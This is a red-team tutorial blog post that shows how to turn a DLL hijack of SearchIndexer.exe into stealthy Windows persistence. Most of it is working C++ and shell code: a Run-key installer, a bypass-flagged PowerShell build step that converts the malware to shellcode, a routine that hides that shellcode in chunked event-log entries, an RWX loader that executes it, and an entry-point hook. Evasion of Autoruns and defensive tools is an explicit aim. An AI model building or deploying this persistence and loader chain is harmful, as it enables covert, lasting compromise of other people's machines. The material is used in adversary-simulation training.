# DLL Hijacking for the masses

Methodology to manually discover a "0-day" DLL hijacking vulnerability and automate it to a stable persistence vector.

- [Ingredients to practical Persistence](#DLLHijackingforthemasses-IngredientstopracticalPersistence)
- [Hunting for DLL Hijacking vulnerabilities](#DLLHijackingforthemasses-HuntingforDLLHijackingvulnerabilities)
  - [Process Monitor](#DLLHijackingforthemasses-ProcessMonitor)
  - [PoC or GTFO](#DLLHijackingforthemasses-PoCorGTFO)
- [RunKeys blast from the past](#DLLHijackingforthemasses-RunKeysblastfromthepast)
  - [Autoruns with a twist!](#DLLHijackingforthemasses-Autorunswithatwist!)
    - [Path improvements](#DLLHijackingforthemasses-Pathimprovements)
  - [Big picture](#DLLHijackingforthemasses-Bigpicture)
- [Automate all the things](#DLLHijackingforthemasses-Automateallthethings)
  - [Tasks Breakdown](#DLLHijackingforthemasses-TasksBreakdown)
  - [Bring along that malware](#DLLHijackingforthemasses-Bringalongthatmalware)
  - [Install()](#DLLHijackingforthemasses-Install())
  - [File-less persistence?](#DLLHijackingforthemasses-File-lesspersistence?)
- [Finalise the msTracer loader](#DLLHijackingforthemasses-FinalisethemsTracerloader)
- [More problems ?](#DLLHijackingforthemasses-Moreproblems?)
  - [Hooking the Entry Point](#DLLHijackingforthemasses-HookingtheEntryPoint)
- [Takeaways](#DLLHijackingforthemasses-Takeaways)
  - [Static vs dynamic sinks](#DLLHijackingforthemasses-Staticvsdynamicsinks)
  - [DLL Hijacking challenges](#DLLHijackingforthemasses-DLLHijackingchallenges)
  - [References](#DLLHijackingforthemasses-References)

# Ingredients to practical Persistence

1. Find a stealthy execution vector
2. Abuse a persistence mechanic
3. Stage further tooling

We will drill down the DLL Hijacking execution vector.

Note: I will try to keep this post C2 agnostic, we just need access to the MalWare DLL file that could be anything custom-made for modularity reasons.

# Hunting for DLL Hijacking vulnerabilities

We need to find a binary we can use for performing the hijack against. 

We ideally want a binary which is **Microsoft signed**, common in the process list, and doesn’t pop a window.

There are many candidates even with these constraints; this post will perform an analysis against "*SearchIndexer.exe".*

## Process Monitor

*Process Monitor* (<https://docs.microsoft.com/en-us/sysinternals/downloads/procmon>) is an advanced monitoring tool for Windows that shows real-time file system, Registry and process/thread activity.

We will be using ProcMon to hunt for missing DLLs.

Open *Process Monitor* and perform the following actions:

1. Select “Filter > Filter...” (Ctrl-L) from the menu bar
2. Include the following filters to the list and once finished, click “apply” and close the window.

   1. Path ends with .dll
   2. Result contains "NOT FOUND"
3. Set "Filter > Drop Filtered Events" so we don’t eat up memory.
4. Use the small toolbar buttons in the top right to disable everything except file system activity.

Copy *SearchIndexer.exe* from C:\Windows\System32\ to a temp folder and execute it.

![](6fd2108c275e1bb97e0e96742689e354cb47ab514ea21d8bd0bf923f676cceed)

You will immediate see a big list of candidate DLLs that could not be found.

Let's pick "**msTracer.dll**" as our candidate DLL.

Let's create a PoC DLL to verify that it works.

## PoC or GTFO

- Create a Windows DLL C++ Project in Visual Studio and name it "msTracer".
- Enter the following example code into the DllMain file and compile.

```
#include <Windows.h>

bool WINAPI DllMain (HMODULE hModule, DWORD reason, LPVOID reserved)
{
	if ( reason != DLL_PROCESS_ATTACH )
		return true;

	MessageBox (0, L"Hi from pan-OS", L"Hijacked ?", 0);

	return TRUE;
}
```

- Copy the resulting msTracer.dll next to SearchIndexer.exe in the temp folder.
- Execute SearchIndexer.exe

![](cac3bef54e4392a414b8e2d80bdfbf69f9b50d40ad6ba2c53cb9f309f8a854cc)

This proves the existence of DLL Hijacking vulnerability.

Step 1 completed: we got ourselves a stealthy execution vector and now need to abuse a persistence mechanic.

However, there is a long road upgrading this PoC to a stable and repetitive persistence vector...

# RunKeys blast from the past

Let's first make sure our hijack still works properly when a logon event occurs

Add our vector into the well-known "CurrentVersion\Run" Autorun registry key as follows

```
reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v Test /d C:\temp\SearchIndexer.exe
```

Log off and login again and make sure that our messagebox still shows.

## Autoruns with a twist!

Start Autoruns from Sysinternals (<https://docs.microsoft.com/en-us/sysinternals/downloads/autoruns>). From the Microsoft page:

Autoruns

This utility, which has the most comprehensive knowledge of auto-starting locations of any startup monitor, shows you what programs are configured to run during system bootup or login, and when you start various built-in Windows applications like Internet Explorer, Explorer and media players. These programs and drivers include ones in your startup folder, Run, RunOnce, and other Registry keys. *Autoruns* reports Explorer shell extensions, toolbars, browser helper objects, Winlogon notifications, auto-start services, and much more. *Autoruns* goes way beyond other autostart utilities.

Once loaded, switch to the “Logon” tab and locate our new run key.

### Path improvements

There are some rare folders under “C:\Windows” which are writable by normal users. We could use one of these to legitimise things a bit. Move SearchIndexer.exe AND msTracer.dll from your temp folder to “C:\Windows\Tasks”.  We’re just looking for path name improvements.

Execute Autoruns again. Can you find our runkey?

![](592a9bd746c1a75c8f47ed9877a2bd50730ccaae581590b72f1914f5bdd826e8)

Our runkey is missing. Why?

Autoruns by default **hides windows entries**, that is, signed binaries under the C:\windows\folder.

![](9c528f1ef9b60b1c036a39a6890426b2ff0cd919bebdef2ab3336ba10d170982)

Go to options and disable hiding windows entries.

![](a6115fb092c2e68e0a053949423c98263acc8b8f94acbcb9973d1bf88c39300f)

By drilling down on a widely abused but misunderstood technique, we managed to come up with a stealthier persistence vector.

## Big picture

Our PoC is complete and we are happy with the results. This same process is a great way to start building any persistence kit. Use reliable techniques, customize with something unique, play out the defender, and prioritize OpSec.

Now we move onto the integration (or "plumbing") into the rest of our tools. Let’s break down what we want so we stay focused:

1. Our technique should be portable and easily installed/removed on any host
2. The stager should remain lightweight and simple (for OpSec)
3. Our DLL malware should not be written directly to disk (for OpSec)
4. Our DLL malware should load and callback when a user logs in

# Automate all the things

Next task is to create our persistence installer.

Create a new Windows C++ executable project in Visual Studio and name it "Matryoshka" (or whatever you feel like).

Matryoshka will be able to install and uninstall persistence and also check if our malware is already installed. A high level initial skeleton is shown below

```
#define StagerDest L""
#define HijackSource L""
#define HijackDest L""
#define RunKeyTitle L""
#define RunKeyPath L"Software\\Microsoft\\Windows\\CurrentVersion\\Run"

BOOL Install();

BOOL UnInstall();

BOOL Exists();

int main() {

	if ( Exists() ) {
		Uninstall();
	}
	else {
		Install();
	}

	return 0;
}
```

## Tasks Breakdown

Let's start filling the blanks and understand what needs to be done piece by piece. Let's do the easy ones first.

First, fill the appropriate locations for our files and registry keys.

```
#define StagerDest L"C:\\Windows\\Tasks\\msTracer.dll"
#define HijackSource L"C:\\Windows\\System32\\SearchIndexer.exe"
#define HijackDest L"C:\\Windows\\Tasks\\SearchIndexer.exe"
#define RunKeyTitle L"Search Indexer"
#define RunKeyPath L"Software\\Microsoft\\Windows\\CurrentVersion\\Run"
```

Check if our persistence is already installed.

```
BOOL Exists () {
	DWORD stgrCheck = GetFileAttributes (StagerDest);
	DWORD hjkCheck = GetFileAttributes (HijackDest);
	return (hjkCheck != INVALID_FILE_ATTRIBUTES && stgrCheck != INVALID_FILE_ATTRIBUTES);
}
```

Uninstalling persistence should also be straightforward.

```
BOOL Uninstall () {
	HKEY hRunKey;
	RegOpenKey (HKEY_CURRENT_USER, RunKeyPath, &hRunKey);
	RegDeleteValue (hRunKey, RunKeyTitle);
	RegCloseKey (hRunKey);

	DeleteFile (HijackDest);
	DeleteFile (StagerDest);

	return TRUE;
}
```

Can you notice a potential bug during persistence uninstall?

What if the process "SearchIndexer.exe" is already running when we attempt to delete it?

Let's add a helper function that will attempt to kill the process prior to uninstalling persistence.

```
void KillProcess (std::wstring path)
{
	HANDLE hSnapShot = CreateToolhelp32Snapshot (TH32CS_SNAPALL, NULL);
	PROCESSENTRY32 pEntry;
	pEntry.dwSize = sizeof (pEntry);
	BOOL hRes = Process32First (hSnapShot, &pEntry);
	while ( hRes )
	{
		if ( path.find (pEntry.szExeFile) != std::wstring::npos )
		{
			HANDLE hProcess = OpenProcess (PROCESS_TERMINATE, 0, (DWORD)pEntry.th32ProcessID);
			if ( hProcess != NULL )
			{
				TerminateProcess (hProcess, 9);
				CloseHandle (hProcess);
			}
		}
		hRes = Process32Next (hSnapShot, &pEntry);
	}
	CloseHandle (hSnapShot);
}
```

## Bring along that malware

When installing persistence, it requires access to the data for our Stager and MalWare DLLs. It couldn’t read them from disk on the victim PC so we need another way to get it. We could pass in the data as some sort of argument, or host it on a server, but there might be a better solution.

PE files (like exes and dlls) support the inclusion of "resources" for embedding static data. These can be things like strings, icons, music, or bitmaps. We’re going to use the “binary” version of this resource mechanism to embed the Stager and MalWare into Matryoshka at runtime. The code you see below is actually retrieving these binary blobs using the xxxResource APIs.

```
	HMODULE hMod = GetModuleHandle (NULL);

	HRSRC malwareRC = FindResource (hMod, MAKEINTRESOURCE (RID_msTracer), L"BINARY");
	std::string msTracer = std::string (
		(LPCSTR)(LockResource (LoadResource (hMod, malwareRC))),
		SizeofResource(hMod, msTracerRC)
		);
```

In Visual Studio, right click Matryoshka and add a New Item. Select "Resource > Resource File (.rc)".

Open "resource.h" and replace its contents with the lines below. Every resource is tracked by a numeric identifier, so these lines help us organize those constants. Keep in mind that the numbers, 139 and 445 are chosen randomly.

```
#define RID_MalWare 139
#define RID_STAGER 445
// newline here
```

Make sure you put a newline at the end, otherwise you might receive compilation errors.

Let's add our binaries as resources. Select "View Code" by rightclicking resource.rc.

To keep this clean, we are filling options for both x86 and x64 architectures.

```
#include "resource.h"
#if defined(WIN64)
RID_MalWare BINARY "..\\ReleaseFolder\\MalWare_x64.bin"
RID_STAGER BINARY "..\\ReleaseFolder\\stager_x64.dll"
#else
RID_MalWare BINARY "..\\ReleaseFolder\\MalWare_x86.bin"
RID_STAGER BINARY "..\\ReleaseFolder\\stager_x86.dll"
#endif
```

We are using a *defined*() check to see if **WIN64** is defined at compilation time.

The problem is that resource files use their own custom pre-processor definitions separate from the defaults.

Therefore, we need to add WIN64 in the "Preprocessor definitions option" of the "Project" properties. (Alt-Enter the project).

Remember to change the configuration to “All Configurations” and the platform to “x64".

![](146c1834a86c4fd6b1a07afaee4c59f1e78fd16d29026591e25fdc5fd64e119f)

We have one last issue to sort out with our Resources. When we load our malware with our Stager, we actually aren’t loading the malware, we need to execute a shellcode blob which will load the malware.

We could do this at runtime, but this complicates our msTracer project. Instead, we’ll simply use sRDI (ConvertTo-Shellcode.ps1).

Still in the property pages for Matryoshka, open “Build Events > Pre-Build Event”. Set “platform” to “All Platforms”, otherwise we won’t actually apply the change to all the property pages we need.

Add the following powershell oneliner that will simply read the malware DLL, convert to shellcode, and write it out to the BIN file we saw earlier.

```
powershell.exe -exec bypass -c "import-module $(ProjectDir)ConvertTo-Shellcode.ps1;[System.IO.File]::WriteAllBytes('$(SolutionDir)Bin\MalWare$(PlatformTarget).bin', (ConvertTo-Shellcode $(SolutionDir)Bin\MalWare$(PlatformTarget).dll Load))"
```

![](2f76fccef47530cbba0e81b81ec5fd3127cf80c497c296a027f776bda423d926)

We include an additional argument to ConvertTo-Shellcode this time, "Load". This is the exported function from our malware DLL. Because we are taking over an existing process for our hijack, we actually want the sRDI bootstrap to lock until our primary malware thread exits.

This argument simply tells sRDI to look for the Load function after it calls DllMain, and execute that as well.

## Install()

```
BOOL Install () {
	HMODULE hMod = GetModuleHandle (NULL);

	HRSRC msTracerRC = FindResource (hMod, MAKEINTRESOURCE (RID_msTracer), L"BINARY");
	std::string msTracer = std::string (
		(LPCSTR)(LockResource (LoadResource (hMod, msTracerRC))),
		SizeofResource(hMod, msTracerRC)
		);

	HRSRC malwareRC = FindResource (hMod, MAKEINTRESOURCE (RID_malware), L"BINARY");
	std::string malware = std::string (
		(LPCSTR)(LockResource (LoadResource (hMod, malwareRC))),
		SizeofResource (hMod, malwareRC)
	);

	if ( msTracer.empty () || malware.empty () )
		return 0;

	// Copy HijackSource to HijackDest
	CopyFile (HijackSource, HijackDest, FALSE);

	// Write msTracer to StagerDest
	DWORD written;
	HANDLE hStager = CreateFile(StagerDest, GENERIC_WRITE, 0, NULL,
		CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
	WriteFile (hStager, msTracer.data (), msTracer.size (), &written, FALSE);
	CloseHandle (hStager);

	// Setup Run key in registry
	HKEY hRunKey;
	RegOpenKey (HKEY_CURRENT_USER, RunKeyPath, &hRunKey);
	RegSetValueEx (hRunKey, RunKeyTitle, 0, REG_SZ, (LPBYTE)HijackDest, sizeof (HijackDest));
	RegCloseKey (hRunKey);

	// Store shellcode into the system

	return TRUE;
}
```

We have done all this work and we haven't yet figured out the most important piece of the puzzle.

Where are we storing the shellcode?

## File-less persistence?

What about storing our shellcode into the event logs?  It's still in the disk "technically" but it's quite stealthier.

Let's introduce a single method, UseEventLogs(), that will add and retrieve data from an Event Log. Essentially, we select a quiet event log to target, and write a series of “events” which are actually chunks of the MalWare shellcode. Later in the msTracer, we will use the same function to extract the data by reading the event log, in this case "Texus", and reconstruct the stage.

**Use Event Logs**

```
#define LogName L"Texus"
#define CategoryId 0x4142
#define ChunkDelta 1423
#define ChunkSize (8 * 1024) // 8 KB
#define LogReadSize (500 * 1024) // 512 KB

static BOOL UseEventLogs (std::string &inData, std::string &outData) {
	HANDLE hEventLog = NULL;
	BOOL result = FALSE;
	DWORD status = ERROR_SUCCESS;
	DWORD dwBytesToRead = LogReadSize;
	DWORD dwBytesRead = 0;
	DWORD dwMinimumBytesToRead = 0;
	PBYTE pBuffer = (PBYTE)malloc (dwBytesToRead);
	PBYTE pTemp = NULL;

	hEventLog = RegisterEventSource (NULL, LogName);
	if ( !hEventLog )
		return FALSE;

	// Read entire event log data

	while ( ERROR_SUCCESS == status )
	{
		if ( ReadEventLog (hEventLog,
			EVENTLOG_SEQUENTIAL_READ | EVENTLOG_FORWARDS_READ,
			0, pBuffer,
			dwBytesToRead,
			&dwBytesRead,
			&dwMinimumBytesToRead) )
			break;

		status = GetLastError ();
		if ( ERROR_INSUFFICIENT_BUFFER == status )
		{
			pTemp = (PBYTE)realloc (pBuffer, dwMinimumBytesToRead);
			if ( NULL == pTemp )
				return FALSE;

			pBuffer = pTemp;
			dwBytesToRead = dwMinimumBytesToRead;
			status = ERROR_SUCCESS;
		}
		else {
			if ( ERROR_HANDLE_EOF != status ) return FALSE;
		}
	}

	// Parse the data

	std::vector<DWORD> seen;
	outData = "";

	PEVENTLOGRECORD pRecord = (PEVENTLOGRECORD)pBuffer;
	while ( (PVOID)pRecord < (pBuffer + dwBytesRead) ) {
		if ( pRecord->EventCategory == CategoryId ) {
			if ( std::find (seen.begin (), seen.end (), pRecord->EventID - ChunkDelta) == seen.end () ) {
				// We haven't copied this chunk yet
				outData.append ((LPSTR)((PBYTE)pRecord + pRecord->DataOffset), pRecord->DataLength);
			}
		}

		pRecord = (PEVENTLOGRECORD)((PBYTE)pRecord + pRecord->Length);
	}

	if ( !outData.empty () ) {
		result = TRUE;
		goto cleanup;
	}
	else if ( !inData.empty () ) {
		DWORD totalChunks = 1;
		DWORD totalWritten = 0;
		DWORD toWrite = 0;
		PBYTE writeBuffer = (PBYTE)inData.data ();

		if ( inData.size () > ChunkSize ) {
			toWrite = ChunkSize;
			totalChunks = (DWORD)(floor (inData.size () / ChunkSize) + 1);
		}

		for ( DWORD i = 0; i < totalChunks; i++ ) {
			if ( i == totalChunks - 1 )// Last Chunk
				toWrite = inData.size () - totalWritten;

			if ( !ReportEvent (hEventLog, EVENTLOG_INFORMATION_TYPE, CategoryId, ChunkDelta + i, NULL, 0, toWrite, NULL, writeBuffer) )
				goto cleanup;

			totalWritten += toWrite;
			writeBuffer += ChunkSize;
		}

		result = TRUE;
	}

cleanup:
	if ( hEventLog )
		CloseEventLog (hEventLog);

	if ( pBuffer )
		free (pBuffer);

	return result;
}
```

# Finalise the msTracer loader

Change our msTracer DLLMain Entry to call our Load() function.

```
bool WINAPI DllMain (HMODULE hModule, DWORD reason, LPVOID reserved)
{
	if ( reason != DLL_PROCESS_ATTACH )
		return true;

	MessageBox (0, L"Hi from pan-OS", L"Hijacked ?", 0);
	// DisableThreadLibraryCalls (hModule);
	// hThread = CreateThread (NULL, 0, Load, NULL, 0, &dwThread);

	return TRUE;
}
```

The Load() function will go through the Event logs and retrieve the shellcode .

```
DWORD WINAPI Load (LPVOID lpParam)
{
	// Messagebox for debugging purposes. Remove this on prod.
	MessageBox (0, L"Working??", L"Working!!", 0);


	// Read the stage
	std::string nextStage;
	UseEventLogs (std::string (), nextStage);
	if ( nextStage.empty () )
		return 0;

	// Copy our shellcode to a clean buffer
	SIZE_T shellcodeSize = nextStage.size ();
	PVOID shellcode = LocalAlloc (LPTR, shellcodeSize);
	CopyMemory (shellcode, nextStage.data (), shellcodeSize);

	// Set to RWX
	DWORD dwProtect = 0;
	if ( !VirtualProtect (shellcode, shellcodeSize, PAGE_EXECUTE_READWRITE, &dwProtect) )
		return 0;

	// Execute the sRDI blob
	((VOID (*)())shellcode)();

	return 0;
}
```

Many defensive solutions don't like RWX pages.  
We can slightly improve the above code by making the page RW and and change it to RX before execution.

One final touch before building the project is to copy the msTracer DLL into the ReleaseFolder as a prebuild event.  
You shoujld know how to do this by now.

```
copy /y $(TargetPath) $(SolutionDir)ReleaseFolder\msTracer_$(PlatformTarget)$(TargetExt)
```

# More problems ?

Putting theory into practice is not always great...

Rebuild the solution and execute SearchIndexer.exe but we don't get any output.  
Opening the task manager, we don't see our process which means it died early.

Let’s recap our execution chain and see if we are missing something:

- SearchIndexer.exe is executed by double clicking
- The Windows loader resolves the DLL imports and locates mstracer.dll
- mstracer.dll is loaded, and our DllMain is called
- Inside DllMain, we start a thread on the Load function, and return TRUE
- The Windows loader finishes and releases the loader lock
- The entry point for SearchIndexer.exe is called

So, what happens after this? Well, SearchIndexer.exe is now in control of the primary thread, and it probably freaks out a little bit because things don’t seem right.

It isn’t running as SYSTEM, mstracer.dll doesn’t export the correct functions, and it isn’t located in the System32 directory.

Additionally, it might require integration with other processes that we haven’t even considered. And it most likely shuts down.

We could reverse engineer SearchIndexer and find out exactly what's happening but this is out of scope and will take significant time.

Last step: SearchIndexer.exe exits from its entry point (and the process closes)

When that occurs, our new thread is killed before it even has a chance to run. How do we fix this problem?   
Well, we can’t simply execute directly from DllMain because it’s unsafe (loader lock).   
We can’t get a thread to start execution until the Windows loading process is finished (loader lock again).   
We could just find another binary that doesn’t exit, but that might take a while.  
So, we have to focus on our last possible chance to take control, when the entry point for SearchIndexer is called. If we can somehow stop step 7 from occurring...

## Hooking the Entry Point

Review the following code and try to understand what it does.

```
#include <TlHelp32.h>
#include <psapi.h>
void HookEntryPoint () {
	// The Ldr loader lock is held while importing dependencies.
	// We need to lookup the entry point of the main executable, and patch in a JMP.
	// Then we can return from DLLMain and takeover execution when initialization is done

#ifdef _WIN64
	BYTE jmpPrefix[] = { 0x48, 0xb8 }; // Mov Rax <Addr>
	BYTE jmpSuffix[] = { 0xff, 0xe0 }; // Jmp Rax
#else
	BYTE jmpPrefix[] = { 0xb8 }; // Mov Eax <Addr>
	BYTE jmpSuffix[] = { 0xff, 0xe0 }; // Jmp Eax
#endif

	WCHAR fileName[MAX_PATH];
	GetProcessImageFileName ((HANDLE)-1, fileName, MAX_PATH);
	std::wstring pathString = std::wstring (fileName);

	HANDLE hSnapShot = CreateToolhelp32Snapshot (TH32CS_SNAPMODULE, GetCurrentProcessId ());

	MODULEENTRY32 pEntry;
	pEntry.dwSize = sizeof (pEntry);
	BOOL hRes = Module32Next (hSnapShot, &pEntry);
	while ( hRes )
	{
		if ( pathString.find (pEntry.szModule) != std::wstring::npos ) {

			PIMAGE_DOS_HEADER dosHeader = (PIMAGE_DOS_HEADER)pEntry.modBaseAddr;
			PIMAGE_NT_HEADERS32 ntHeader = (PIMAGE_NT_HEADERS32)(pEntry.modBaseAddr + dosHeader->e_lfanew);
			PBYTE pEntryPoint = pEntry.modBaseAddr + ntHeader->OptionalHeader.AddressOfEntryPoint;

			DWORD old;
			DWORD patchSize = sizeof (jmpPrefix) + sizeof (PBYTE) + sizeof (jmpSuffix);
			VirtualProtect ((PVOID)pEntryPoint, patchSize, 0x40, &old);

			PBYTE LoopHookAddress = (PBYTE)LoopHook;
			RtlCopyMemory (pEntryPoint, jmpPrefix, sizeof (jmpPrefix));
			RtlCopyMemory ((pEntryPoint + sizeof (jmpPrefix)), &LoopHookAddress, sizeof (LoopHookAddress));
			RtlCopyMemory ((pEntryPoint + sizeof (jmpPrefix) + sizeof (LoopHookAddress)), jmpSuffix, sizeof (jmpSuffix));

			VirtualProtect ((PVOID)pEntryPoint, patchSize, old, &old);

			break;
		}
		hRes = Module32Next (hSnapShot, &pEntry);
	}

	CloseHandle (hSnapShot);

	return;
}

void LoopHook () {
	WaitForSingleObject (hThread, INFINITE);
	ExitProcess (0);
	return;
}
```

The entry point for the primary binary is identified, and a patch is written to memory to redirect execution to a function where we infinitely wait for our thread to finish: WaitForSingleObject (hThread, INFINITE);

Now, add a call to our HookEntryPoint function in DllMain.

Done :smile:

# Takeaways

## Static vs dynamic sinks

Our hijacking was probably a result of a dynamic sink (i.e. LoadLibrary). Hijacks are more complicated to implement when part of a static sink (IAT). We need to ensure our export table supplies the required import names of our parent module before we have control over execution. In addition, by the time we have control of execution the addresses in our EAT will have already been patched into the parent module. This complicates any solution which would just rebuild the export table at run time.

## DLL Hijacking challenges

There were a few critical reasons that exploitation was so trivial in our example:

1) We don’t maintain the stability of the source process. In most instances, it will exit, crash, or otherwise misbehave as a result of our hijack. After all, it’s likely loading this DLL for a reason.  
->     Stability of the source process: Use function proxying, avoid loader lock.

2) We don’t maintain code execution in the source process. As an extension of 1, we are simply executing our malware externally. We don’t care if the process stays up, or even what happens after we “pop our shell”.  
->     Maintaining code execution inter-process: Use proxying and/or function hooking.

3) We don’t care about loader lock. Because our entry point is so simple, we don’t have to worry about executing complex code inside DllMain while the loader lock is held (which can be dangerous).  
->     Complexities of loader lock: Use new threads and/or function hooking.

4) We don’t have to worry about export names. Because this hijack occurs as a result of LoadLibrary, our malicious DLL doesn’t need to include any specific export names or ordinals.  
->     Static export names: Use post-build cloning, static definitions, linker comments, etc.

## References

<https://www.netspi.com/blog/technical/adversary-simulation/adaptive-dll-hijacking/>